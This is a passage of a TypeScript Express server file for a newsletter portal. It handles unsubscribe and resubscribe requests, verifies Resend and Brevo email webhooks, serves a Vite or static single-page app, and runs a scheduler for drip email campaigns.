            maskedEmail: maskContact('email', subscriber.email),
            replyToEmail: REQUIRED_REPLY_TO_EMAIL,
          })
        );
      return;
    }

    res
      .status(200)
      .type('html')
      .send(
        renderUnsubscribeHtmlPage({
          mode: 'confirm',
          token,
          maskedEmail: maskContact('email', subscriber.email),
          replyToEmail: REQUIRED_REPLY_TO_EMAIL,
        })
      );
    return;
  }

  // POST handler: works with zero auth for RFC-8058 one-click AND browser button submit
  if (!verified.valid) {
    // Support legacy random hex tokens only on POST for backward compatibility
    const legacyUpdated = unsubscribeSubscriberByToken(token);
    if (legacyUpdated) {
      broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });
      if (isOneClickClientPost) {
        res.status(200).json({ ok: true, status: 'unsubscribed' });
      } else {
        res
          .status(200)
          .type('html')
          .send(
            renderUnsubscribeHtmlPage({
              mode: 'unsubscribed',
              maskedEmail: maskContact('email', legacyUpdated.email),
              replyToEmail: REQUIRED_REPLY_TO_EMAIL,
            })
          );
      }
      return;
    }

    if (isOneClickClientPost) {
      res.status(400).json({ error: verified.reason || 'Invalid unsubscribe token.' });
    } else {
      res
        .status(400)
        .type('html')
        .send(
          renderUnsubscribeHtmlPage({
            mode: 'invalid',
            message: verified.reason || 'Invalid or expired unsubscribe token.',
            replyToEmail: REQUIRED_REPLY_TO_EMAIL,
          })
        );
    }
    return;
  }

  if (!subscriber && verified.subscriberId && verified.email) {
    subscriber = getSubscriberByIdAndEmail(verified.subscriberId, verified.email);
  }

  if (!subscriber) {
    if (isOneClickClientPost) {
      res.status(200).json({ ok: true, idempotent: true, status: 'unsubscribed' });
    } else {
      res
        .status(200)
        .type('html')
        .send(
          renderUnsubscribeHtmlPage({
            mode: 'unsubscribed',
            maskedEmail: verified.email ? maskContact('email', verified.email) : undefined,
            replyToEmail: REQUIRED_REPLY_TO_EMAIL,
          })
        );
    }
    return;
  }

  const nextStatus: SubscriberStatus = action === 'resubscribe' ? 'subscribed' : 'unsubscribed';
  const updated =
    updateNewsletterSubscriberStatus(
      subscriber.id,
      nextStatus,
      nextStatus === 'unsubscribed' ? reason || 'Recipient unsubscribed via link' : ''
    ) ?? subscriber;

  broadcastEvent('newsletter_updated', { subscribers: listNewsletterSubscribers() });

  if (isOneClickClientPost) {
    res.status(200).json({ ok: true, status: updated.status });
    return;
  }

  res
    .status(200)
    .type('html')
    .send(
      renderUnsubscribeHtmlPage({
        mode: updated.status === 'subscribed' ? 'resubscribed' : 'unsubscribed',
        token,
        maskedEmail: maskContact('email', updated.email),
        replyToEmail: REQUIRED_REPLY_TO_EMAIL,
      })
    );
}

app.get('/unsubscribe', (req, res) => {
  void handleUnsubscribeHttp(req, res);
});

app.post('/unsubscribe', (req, res) => {
  void handleUnsubscribeHttp(req, res);
});

app.get('/api/newsletter/unsubscribe', (req, res) => {
  void handleUnsubscribeHttp(req, res);
});

app.post('/api/newsletter/unsubscribe', (req, res) => {
  void handleUnsubscribeHttp(req, res);
});

// Resend Webhook Verification & Event Handler (Svix HMAC-SHA256)
async function handleResendWebhookHttp(req: Request, res: Response): Promise<void> {
  const webhookSecret = (process.env.RESEND_WEBHOOK_SECRET || '').trim();
  if (!webhookSecret) {
    res
      .status(503)
      .json({ error: 'RESEND_WEBHOOK_SECRET is not configured in server environment variables.' });
    return;
  }
  const rawBody = (req as Request & { rawBody?: string }).rawBody ?? JSON.stringify(req.body ?? {});

  const check = await verifyResendWebhookSignature(
    {
      svixId: String(req.headers['svix-id'] ?? ''),
      svixTimestamp: String(req.headers['svix-timestamp'] ?? ''),
      svixSignature: String(req.headers['svix-signature'] ?? ''),
    },
    rawBody,
    webhookSecret
  );

  if (!check.valid) {
    res.status(401).json({ error: check.reason || 'Unauthorized webhook signature.' });
    return;
  }

  const event = (req.body ?? {}) as {
    type?: string;
    created_at?: string;
    data?: {
      email_id?: string;
      to?: string[] | string;
      created_at?: string;
      bounce?: { type?: string };
    };
  };

  const eventType = String(event.type ?? '').trim();
  const toList = Array.isArray(event.data?.to)
    ? event.data!.to.map(String)
    : event.data?.to
    ? [String(event.data.to)]
    : [];

  const result = applyResendWebhookEvent({
    eventType,
    recipientEmails: toList,
    resendMessageId: String(event.data?.email_id ?? ''),
    bounceType: String(event.data?.bounce?.type ?? ''),
    occurredAt: event.data?.created_at || event.created_at,
    rawPayload: rawBody,
  });

  broadcastEvent('newsletter_updated', {
    subscribers: listNewsletterSubscribers(),
    sendLogs: listNewsletterSendLogs(150),
  });

  res.status(200).json({ ok: true, eventType, ...result });
}

app.post('/api/webhooks/resend', (req, res) => {
  void handleResendWebhookHttp(req, res);
});

app.post('/webhooks/resend', (req, res) => {
  void handleResendWebhookHttp(req, res);
});

async function handleProviderWebhookHttp(
  provider: 'brevo',
  req: Request,
  res: Response
): Promise<void> {
  const expectedSecret = (process.env.BREVO_WEBHOOK_SECRET || '').trim();
  if (expectedSecret) {
    const supplied =
      String(req.query.token ?? '').trim() ||
      extractBearerToken(req.headers.authorization) ||
      String(req.headers['x-webhook-secret'] ?? '').trim();
    const ok = await verifyEnvAdminAccessCode(supplied, expectedSecret);
    if (!ok) {
      res.status(401).json({ error: `Unauthorized ${provider} webhook request.` });
      return;
    }
  }
  const rawBody = (req as Request & { rawBody?: string }).rawBody ?? JSON.stringify(req.body ?? {});
  const events = parseBrevoWebhookEvents(req.body);
  const summary = applyNormalizedWebhookEvents(events, rawBody);
  broadcastEvent('newsletter_updated', {
    subscribers: listNewsletterSubscribers(500),
    sendLogs: listNewsletterSendLogs(300),
  });
  res.status(200).json({ ok: true, provider, ...summary });
}

app.get('/api/webhooks/brevo', (_req, res) => {
  res.json({ ok: true, provider: 'brevo' });
});
app.post('/api/webhooks/brevo', (req, res) => {
  void handleProviderWebhookHttp('brevo', req, res);
});
app.get('/webhooks/brevo', (_req, res) => {
  res.json({ ok: true, provider: 'brevo' });
});
app.post('/webhooks/brevo', (req, res) => {
  void handleProviderWebhookHttp('brevo', req, res);
});

// ============================================================================
// VITE / STATIC SPA SERVING
// ============================================================================

async function startServer() {
  const httpServer = http.createServer(app);

  if (process.env.NODE_ENV !== 'production') {
    const { createServer } = await import('vite');
    const vite = await createServer({
      server: {
        middlewareMode: true,
        hmr: false,
        ws: false,
      },
      appType: 'spa',
    });

    app.get('/@vite/client', async (_req, res, next) => {
      try {
        const transformed = await vite.transformRequest('/@vite/client');
        if (!transformed) {
          next();
          return;
        }
        const safeCode = transformed.code.replace(
          'transport.connect(createHMRHandler(handleMessage));',
          '/* HMR WebSocket disabled */'
        );
        res.setHeader('Content-Type', 'application/javascript');
        res.send(safeCode);
      } catch {
        next();
      }
    });

    app.get('/@vite-plugin-pwa/pwa-entry-point-loaded', (_req, res) => {
      res.setHeader('Content-Type', 'application/javascript');
      res.setHeader('Cache-Control', 'no-store');
      res.send('export default function registerDevSW() {}\n');
    });

    app.get('/dev-sw.js', (_req, res) => {
      res.setHeader('Content-Type', 'application/javascript');
      res.setHeader('Cache-Control', 'no-store');
      res.send(
        "self.addEventListener('install', () => self.skipWaiting());\n" +
          "self.addEventListener('activate', (e) => { e.waitUntil(self.registration.unregister()); });\n"
      );
    });

    app.use(vite.middlewares);
  } else {
    const distDir = path.resolve(process.cwd(), 'dist');
    app.use(express.static(distDir));
    app.get('*', (_req, res) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  recoverInterruptedDripWaves();

  const dripSchedulerTimer = setInterval(async () => {
    if (isDripTickRunning) return;
    if (!hasAnyEmailProviderConfigured(getProcessEmailProviderConfig())) return;
    isDripTickRunning = true;
    try {
      const dueIds = listDueDripCampaignIds(new Date().toISOString());
      for (const dripId of dueIds) {
        await processDripWave(dripId);
      }
    } catch (err) {
      console.error('Drip campaign tick error:', err);
    } finally {
      isDripTickRunning = false;
    }
  }, 15_000);
  dripSchedulerTimer.unref?.();

  if (isPassenger || typeof PORT === 'string') {
    httpServer.listen(PORT as number, () => {
      console.log(`UTAH Portal server listening under Passenger (${PORT})`);
    });
  } else {
    httpServer.listen(PORT, '0.0.0.0', () => {
      console.log(`UTAH Portal server listening on http://localhost:${PORT}`);
    });
  }
}

startServer();
